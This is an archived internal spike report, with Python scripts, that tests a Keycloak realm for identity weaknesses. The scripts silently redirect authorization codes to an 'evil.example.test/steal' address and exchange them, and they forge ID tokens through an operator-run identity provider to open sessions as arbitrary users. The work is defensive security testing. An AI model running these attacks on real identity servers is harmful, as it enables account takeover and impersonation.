> Archived from TICK-1874, comment `01a2ba4c-9f55-7271-80c3-945244b43e0c`, 2026-12-28T01:38:33Z. Author: Technical Architect.

## Spike report

**Verdict:** U1, U3, U4 and U5 confirmed. U2 holds for our payload but isn't pinned (change 1).
**Hypotheses and pass/fail, set before the run:**
- U2 passes if a client from the `EnsureHostClient` payload can't start device login.
- U1 is confirmed if a code reaches the unregistered-by-admin address with no page shown.
- U3 passes if the claims include no `name`, `email` or `preferred_username`.
- U4 passes if only an exact string match is accepted.
- U5 is confirmed if Keycloak accepts the split-host config and a token signed by the operator.

**Setup:**
- `quay.io/keycloak/keycloak:26.8.1` in `start-dev`, with `deploy/compose/keycloak/import/realm-nava.json` imported unchanged from `main@2b58b279`.
- The client was created as the `nava-onboarding` service account through `/clients-registrations/default`, the same route and payload as `hostclient.go`. The provider was created through the admin API as the same account.
- Python 3 with requests 2.32.5, PyJWT 2.15.1 and cryptography. A local stub on the host played both the customer's login page and the operator's token and key server.
- Windows 11 with Docker 29.9.3. No CPU-heavy work. The container was removed afterwards.

**Raw results (trimmed):**
```
== U2 (exact EnsureHostClient payload)
  created client: consentRequired=False publicClient=True directAccessGrants=False implicit=False serviceAccounts=False
  attributes: {'nava.registered': 'true', 'pkce.code.challenge.method': 'S256'}
  device authorization: HTTP 400 {"error":"unauthorized_client","error_description":"Client is not allowed to initiate OAuth 2.0 Device Authorization Grant. The flow is disabled for the client."}
  password grant: HTTP 400 {"error":"unauthorized_client","error_description":"Client not allowed for direct access grants"}
  implicit: HTTP 302 …/cb#error=unauthorized_client
  client_credentials: HTTP 401 "Public client not allowed to retrieve service account"
  ciba: HTTP 401 "Client not allowed OIDC CIBA Grant"
== U2b (same route, switches on)
  register with device+password+exchange: HTTP 201
  stored: directAccessGrants=True device=true exchange=true
  device authorization (with PKCE): HTTP 200 {"device_code":"<redacted>","user_code":"<redacted>",…}
  password grant: HTTP 200, token azp=<client> aud=nava-api
== U1
  first login via GOOD: 302 code
  no prompt   -> EVIL: HTTP 302 goes to https://evil.example.test/steal with a code ; page shown=no
  code exchanged at EVIL redirect: 200
  prompt=none -> EVIL: HTTP 302 goes to https://evil.example.test/steal with a code ; page shown=no
  code exchanged at EVIL redirect: 200
== U3
  access token claims: ['aud','auth_time','azp','exp','iat','iss','jti','scope','sid','sub','typ']
  userinfo: HTTP 200 {"sub":"81ae22ea-…"}
  with scope=organization: + organization= {'tenant-a': {'id': '00000000-0000-4000-8000-0000000000a1'}}
== U4 (registered https://app.example.test:8443/cb)
  exact -> 302 ACCEPTED; every variant listed above -> 400 refused
  registered https://app.example.test/go?to=a: ?to=a ACCEPTED; ?to=b, ?to=a&x=1, no query -> 400
== U5
  create IdP (authorizationUrl host 127.0.0.1, tokenUrl/jwksUrl host host.docker.internal, no issuer): HTTP 201
  link IdP to org tenant-a: HTTP 204
  forged login #1: Keycloak session for sub=8c34322a-… org={'tenant-a': …} (stub calls ['authorize','token','jwks'])
  forged login #2, same sub: same user sub=8c34322a-…
  set issuer=https://login.customer.example/realm: HTTP 204
  forged login, real issuer + operator jwks: session for sub=8c34322a-…
```
In U5, the stub's "login page" returned a made-up code. Keycloak never checks that code itself: it only passes it to the `tokenUrl`. **Inferred:** so the operator needs no staff member at all. They start a sign-in in their own browser and call the callback with any code.

**Implications:**
- The Medium for route 1 holds: there is no consent step and `prompt=none` is silent.
- High for the staff sign-in server is backed by a working attack.
- Changes 1 to 4 above.

**Rerun:**
1. `docker run -p 127.0.0.1:28681:8080 -e KC_BOOTSTRAP_ADMIN_USERNAME=admin -e KC_BOOTSTRAP_ADMIN_PASSWORD=$KC_ADMIN_PASSWORD -v <dir>/import:/opt/keycloak/data/import:ro quay.io/keycloak/keycloak:26.8.1 start-dev --import-realm`, with `realm-nava.json` in `import/`.
2. `pip install requests pyjwt cryptography`, then `python spike.py` and `python u5.py`. Port 28690 must be free on the host.

<details><summary>spike.py (U1 to U4)</summary>

```python
# TICK-1874 / RFC-061 spike: U1-U5 against Keycloak 26.8.1 with the repo's realm-nava.json.
# Throwaway. Never prints secrets.
import os, base64, hashlib, json, re, secrets, sys, threading, time, html
from http.server import BaseHTTPRequestHandler, HTTPServer
from urllib.parse import urlparse, parse_qs, urlencode
import requests

KC = "http://127.0.0.1:28681"
R = KC + "/realms/nava"
OIDC = R + "/protocol/openid-connect"
realm = json.load(open("import/realm-nava.json", encoding="utf-8"))
secret = {c["clientId"]: c.get("secret") for c in realm["clients"]}
pw = {u["username"]: u["credentials"][0]["value"] for u in realm["users"] if u.get("credentials")}

def onboarding_token():
    r = requests.post(OIDC + "/token", data={"grant_type": "client_credentials", "client_id": "nava-onboarding", "client_secret": secret["nava-onboarding"]})
    r.raise_for_status(); return r.json()["access_token"]

def admin_token():
    r = requests.post(KC + "/realms/master/protocol/openid-connect/token", data={"grant_type": "password", "client_id": "admin-cli", "username": "admin", "password": os.environ["KC_ADMIN_PASSWORD"]})
    r.raise_for_status(); return r.json()["access_token"]

def show(label, r):
    body = r.text[:200].replace("\n", " ")
    print(f"  {label}: HTTP {r.status_code} loc={r.headers.get('Location','')[:120]} body={body}")

def register(tok, cid, redirects, extra=None):
    c = {"clientId": cid, "name": cid, "enabled": True, "publicClient": True, "standardFlowEnabled": True,
         "directAccessGrantsEnabled": False, "implicitFlowEnabled": False, "serviceAccountsEnabled": False,
         "redirectUris": redirects, "webOrigins": [], "attributes": {"pkce.code.challenge.method": "S256", "nava.registered": "true"},
         "defaultClientScopes": ["basic", "nava-idp", "nava-api-audience"], "optionalClientScopes": ["organization"]}
    if extra:
        for k, v in extra.items():
            if k == "attributes": c["attributes"].update(v)
            else: c[k] = v
    return requests.post(R + "/clients-registrations/default", json=c, headers={"Authorization": "Bearer " + tok})

def read_client(atok, cid):
    r = requests.get(KC + "/admin/realms/nava/clients", params={"clientId": cid}, headers={"Authorization": "Bearer " + atok})
    return r.json()[0]

def pkce():
    v = secrets.token_urlsafe(48)
    return v, base64.urlsafe_b64encode(hashlib.sha256(v.encode()).digest()).rstrip(b"=").decode()

def auth_url(cid, redirect, challenge, **kw):
    q = {"client_id": cid, "redirect_uri": redirect, "response_type": "code", "scope": "openid", "state": "s", "nonce": "n",
         "code_challenge": challenge, "code_challenge_method": "S256"}
    q.update(kw); return OIDC + "/auth?" + urlencode(q)

class S(requests.Session):
    # Keycloak marks its cookies Secure; the spike runs on http://127.0.0.1, so un-flag them.
    def request(self, *a, **k):
        r = super().request(*a, **k)
        for c in self.cookies: c.secure = False
        return r

def login(s, url, user):
    r = s.get(url, allow_redirects=False)
    hops = 0
    while r.status_code in (302, 303) and r.headers["Location"].startswith(KC) and hops < 5:
        r = s.get(r.headers["Location"], allow_redirects=False); hops += 1
    if r.status_code in (302, 303):
        return r
    # Possibly identity-first (username only) then password.
    for _ in range(3):
        m = re.search(r'action="([^"]+)"', r.text)
        if not m:
            return r
        action = html.unescape(m.group(1))
        data = {"username": user}
        if 'name="password"' in r.text:
            data["password"] = pw[user]
        r = s.post(action, data=data, allow_redirects=False)
        if r.status_code in (302, 303):
            loc = r.headers["Location"]
            if loc.startswith(KC):
                r = s.get(loc, allow_redirects=False)
                if r.status_code in (302, 303): return r
                continue
            return r
    return r

def code_of(r):
    q = parse_qs(urlparse(r.headers.get("Location", "")).query)
    return q.get("code", [None])[0], q.get("error", [None])[0]

def exchange(cid, redirect, code, verifier):
    return requests.post(OIDC + "/token", data={"grant_type": "authorization_code", "client_id": cid, "redirect_uri": redirect, "code": code, "code_verifier": verifier})

def claims(t):
    p = t.split(".")[1]; p += "=" * (-len(p) % 4)
    return json.loads(base64.urlsafe_b64decode(p))

print("== environment")
print("  keycloak", requests.get(KC + "/admin/serverinfo", headers={"Authorization": "Bearer " + admin_token()}).json()["systemInfo"]["version"])
otok = onboarding_token(); atok = admin_token()
GOOD = "https://app.example.test:8443/cb"
EVIL = "https://evil.example.test/steal"
cid = "spike-host-" + secrets.token_hex(3)

print("== U2 device login / other redirect-less grants on a host client registered exactly as EnsureHostClient does")
r = register(otok, cid, [GOOD, EVIL]); show("register (onboarding account, registration service)", r)
c = read_client(atok, cid)
print("  created client: consentRequired=%s publicClient=%s directAccessGrants=%s implicit=%s serviceAccounts=%s" % (c["consentRequired"], c["publicClient"], c["directAccessGrantsEnabled"], c["implicitFlowEnabled"], c["serviceAccountsEnabled"]))
print("  attributes:", {k: v for k, v in c["attributes"].items() if any(x in k for x in ("device", "ciba", "exchange", "pkce", "post.logout", "frontchannel", "nava"))})
show("device authorization", requests.post(OIDC + "/auth/device", data={"client_id": cid, "scope": "openid"}))
show("password grant", requests.post(OIDC + "/token", data={"grant_type": "password", "client_id": cid, "username": "alice@tenant-a.test", "password": pw["alice@tenant-a.test"]}))
show("implicit", requests.get(auth_url(cid, GOOD, "x", response_type="token"), allow_redirects=False))
show("client_credentials", requests.post(OIDC + "/token", data={"grant_type": "client_credentials", "client_id": cid}))
show("ciba", requests.post(OIDC + "/ext/ciba/auth", data={"client_id": cid, "scope": "openid", "login_hint": "alice@tenant-a.test"}))

print("== U2b can the onboarding account register a host client WITH device login / password grant switched on?")
cid2 = cid + "-dev"
r = register(otok, cid2, [GOOD], {"directAccessGrantsEnabled": True, "attributes": {"oauth2.device.authorization.grant.enabled": "true", "standard.token.exchange.enabled": "true"}})
show("register with device+password+exchange", r)
if r.status_code == 201:
    c2 = read_client(atok, cid2)
    print("  stored: directAccessGrants=%s device=%s exchange=%s" % (c2["directAccessGrantsEnabled"], c2["attributes"].get("oauth2.device.authorization.grant.enabled"), c2["attributes"].get("standard.token.exchange.enabled")))
    vv, cc = pkce(); d = requests.post(OIDC + "/auth/device", data={"client_id": cid2, "scope": "openid", "code_challenge": cc, "code_challenge_method": "S256"}); show("device authorization (with PKCE)", d)
    t = requests.post(OIDC + "/token", data={"grant_type": "password", "client_id": cid2, "username": "alice@tenant-a.test", "password": pw["alice@tenant-a.test"]})
    show("password grant", t)
    if t.ok:
        cl = claims(t.json()["access_token"]); print("  token azp=%s aud=%s" % (cl.get("azp"), cl.get("aud")))

print("== U1 signed-in user sent to the extra address without being asked?")
s = S()
v, ch = pkce()
r = login(s, auth_url(cid, GOOD, ch), "alice@tenant-a.test")
code, err = code_of(r); print("  first login via GOOD:", r.status_code, "code" if code else ("error=%s" % err), r.headers.get("Location", "")[:60] if not code else "")
for label, extra in (("no prompt", {}), ("prompt=none", {"prompt": "none"})):
    v, ch = pkce()
    r = s.get(auth_url(cid, EVIL, ch, **extra), allow_redirects=False)
    loc = r.headers.get("Location", "")
    code, err = code_of(r)
    print(f"  {label} -> EVIL: HTTP {r.status_code} goes to {loc.split('?')[0]} with {'a code' if code else 'error='+str(err)} ; page shown={'yes' if r.status_code==200 else 'no'}")
    if code:
        t = exchange(cid, EVIL, code, v)
        print("  code exchanged at EVIL redirect (public client + PKCE, attacker has verifier):", t.status_code)
        tok = t.json()

print("== U3 what does the token from the unapproved app hold?")
at = claims(tok["access_token"]); it = claims(tok["id_token"])
print("  access token claims:", sorted(at.keys()))
print("  azp=%s aud=%s has name/email: %s" % (at.get("azp"), at.get("aud"), [k for k in ("name", "email", "preferred_username", "given_name", "family_name", "organization", "tenant_id") if k in at]))
print("  id token claims:", sorted(it.keys()))
u = requests.get(OIDC + "/userinfo", headers={"Authorization": "Bearer " + tok["access_token"]}); show("userinfo", u)
print("  scope granted:", tok.get("scope"))
# organization scope requested explicitly
v, ch = pkce()
r = s.get(auth_url(cid, EVIL, ch, scope="openid organization"), allow_redirects=False)
code, err = code_of(r)
if code:
    t2 = exchange(cid, EVIL, code, v).json(); a2 = claims(t2["access_token"])
    print("  with scope=organization: claims", sorted(a2.keys()), "organization=", a2.get("organization"))

print("== U4 redirect matching")
for cand in ["https://app.example.test:8443/cb", "https://app.example.test/cb", "https://app.example.test:443/cb", "https://app.example.test:8443/cb/", "https://app.example.test:8443/cb/x", "https://APP.example.test:8443/cb", "https://app.example.test:8443/CB", "https://app.example.test:8443/cb?x=1", "https://app.example.test:8443/cb#f", "https://app.example.test:8443/x/../cb", "https://app.example.test:8443/cb%2f..", "http://app.example.test:8443/cb", "https://app.example.test.:8443/cb", "https://user@app.example.test:8443/cb"]:
    v, ch = pkce()
    r = s.get(auth_url(cid, cand, ch), allow_redirects=False)
    print(f"  {cand:45s} -> {r.status_code} {'ACCEPTED -> '+r.headers.get('Location','').split('?')[0] if r.status_code in (302,303) else 'refused'}")
# registered with ?query
cid3 = cid + "-q"
r = register(otok, cid3, ["https://app.example.test/go?to=a"]); show("register redirect with query", r)
for cand in ["https://app.example.test/go?to=a", "https://app.example.test/go?to=b", "https://app.example.test/go?to=a&x=1", "https://app.example.test/go"]:
    v, ch = pkce(); r = s.get(auth_url(cid3, cand, ch), allow_redirects=False)
    print(f"  {cand:45s} -> {r.status_code} {'ACCEPTED' if r.status_code in (302,303) else 'refused'}")
```
</details>

<details><summary>u5.py (U5)</summary>

```python
# U5: a staff sign-in server whose login page is "real" but whose token and key addresses are the operator's.
# The stub plays both: /authorize stands in for the customer's real login page (it just redirects back with a code),
# /token and /jwks are the operator's server, which signs any identity it likes.
exec(open("spike.py", encoding="utf-8").read().split('print("== environment")')[0])
import jwt
from cryptography.hazmat.primitives.asymmetric import rsa
from jwt.algorithms import RSAAlgorithm

key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
jwk = json.loads(RSAAlgorithm.to_jwk(key.public_key())); jwk.update(kid="op-1", use="sig", alg="RS256")
FORGE = {"sub": None, "iss": None}
calls = []

class H(BaseHTTPRequestHandler):
    def log_message(self, *a): pass
    def do_GET(self):
        u = urlparse(self.path); q = parse_qs(u.query)
        if u.path == "/authorize":  # the "real" login page: the user signs in, it redirects back with a code
            calls.append("authorize"); FORGE["nonce"] = q.get("nonce", [None])[0]
            self.send_response(302)
            self.send_header("Location", q["redirect_uri"][0] + "?" + urlencode({"code": "c-" + secrets.token_hex(4), "state": q["state"][0]}))
            self.end_headers()
        elif u.path == "/jwks":
            calls.append("jwks"); self._json({"keys": [jwk]})
    def do_POST(self):
        calls.append("token")
        now = int(time.time())
        claims = {"iss": FORGE["iss"] or "https://anything.example", "aud": "nava-broker-spike", "sub": FORGE["sub"],
                  "email": FORGE["sub"] + "@tenant-a.test", "email_verified": True, "given_name": "Vic", "family_name": "Tim", "iat": now, "exp": now + 300, "nonce": FORGE.get("nonce")}
        idt = jwt.encode(claims, key, algorithm="RS256", headers={"kid": "op-1"})
        self._json({"access_token": "x", "token_type": "Bearer", "id_token": idt, "expires_in": 300})
    def _json(self, o):
        b = json.dumps(o).encode(); self.send_response(200); self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(b))); self.end_headers(); self.wfile.write(b)

VICTIM = "victim-" + secrets.token_hex(3)
srv = HTTPServer(("0.0.0.0", 28690), H); threading.Thread(target=srv.serve_forever, daemon=True).start()
atok = admin_token(); otok = onboarding_token(); H_ = {"Authorization": "Bearer " + otok}
alias = "idp-forge-" + secrets.token_hex(2)

def make_idp(issuer):
    cfg = {"clientId": "nava-broker-spike", "clientSecret": "unused", "clientAuthMethod": "client_secret_post",
           "authorizationUrl": "http://127.0.0.1:28690/authorize",              # host 1: what staff see
           "tokenUrl": "http://host.docker.internal:28690/token",               # host 2: operator's
           "jwksUrl": "http://host.docker.internal:28690/jwks",                 # host 2: operator's
           "validateSignature": "true", "useJwksUrl": "true", "syncMode": "IMPORT", "defaultScope": "openid email"}
    if issuer: cfg["issuer"] = issuer
    return {"alias": alias, "providerId": "oidc", "enabled": True, "trustEmail": False,
            "firstBrokerLoginFlowAlias": "nava-first-broker-login", "config": cfg}

print("== U5 create, as the onboarding account, an IdP whose token/jwks host differs from its login page, no issuer")
r = requests.post(KC + "/admin/realms/nava/identity-provider/instances", json=make_idp(None), headers=H_); show("create IdP", r)
orgs = requests.get(KC + "/admin/realms/nava/organizations", params={"search": "tenant-a"}, headers=H_).json()
org = [o for o in orgs if o["alias"] == "tenant-a"][0]
r = requests.post(KC + f"/admin/realms/nava/organizations/{org['id']}/identity-providers", data=json.dumps(alias), headers={**H_, "Content-Type": "application/json"}); show("link IdP to org tenant-a", r)
cid = "spike-u5-" + secrets.token_hex(2); register(otok, cid, ["https://app.example.test/cb"])

def broker_login(sub, iss=None):
    FORGE["sub"], FORGE["iss"] = sub, iss
    s = S(); v, ch = pkce()
    r = s.get(auth_url(cid, "https://app.example.test/cb", ch, kc_idp_hint=alias, scope="openid organization"), allow_redirects=False)
    for _ in range(8):
        if r.status_code not in (302, 303): break
        loc = r.headers["Location"]
        if loc.startswith("https://app.example.test/cb"): break
        r = s.get(loc, allow_redirects=False)
    code, err = code_of(r)
    if not code:
        print("  no code:", r.status_code, r.headers.get("Location", "")[:120], re.sub(r"\s+", " ", re.sub(r"<[^>]+>", " ", re.sub(r"(?s)<script.*?</script>", "", r.text)))[:400], re.findall(r'name="([^"]+)"', r.text)); return None
    t = exchange(cid, "https://app.example.test/cb", code, v).json(); return claims(t["access_token"])

for label, sub, iss in (("forged login #1, no issuer configured", VICTIM, None),
                        ("forged login #2, same sub (existing user)", VICTIM, None)):
    c = broker_login(sub, iss)
    if c: print(f"  {label}: Keycloak session for sub={c['sub']} org={c.get('organization')} (stub calls {calls})")
    calls.clear()

print("== U5b same IdP with issuer set to the customer's real issuer; operator signs a token claiming that issuer")
rep = requests.get(KC + f"/admin/realms/nava/identity-provider/instances/{alias}", headers=H_).json()
rep["config"]["issuer"] = "https://login.customer.example/realm"
show("set issuer", requests.put(KC + f"/admin/realms/nava/identity-provider/instances/{alias}", json=rep, headers=H_))
c = broker_login(VICTIM, "https://login.customer.example/realm")
if c: print(f"  forged login with real issuer + operator jwks: session for sub={c['sub']} (stub calls {calls})")
srv.shutdown()
```
</details>
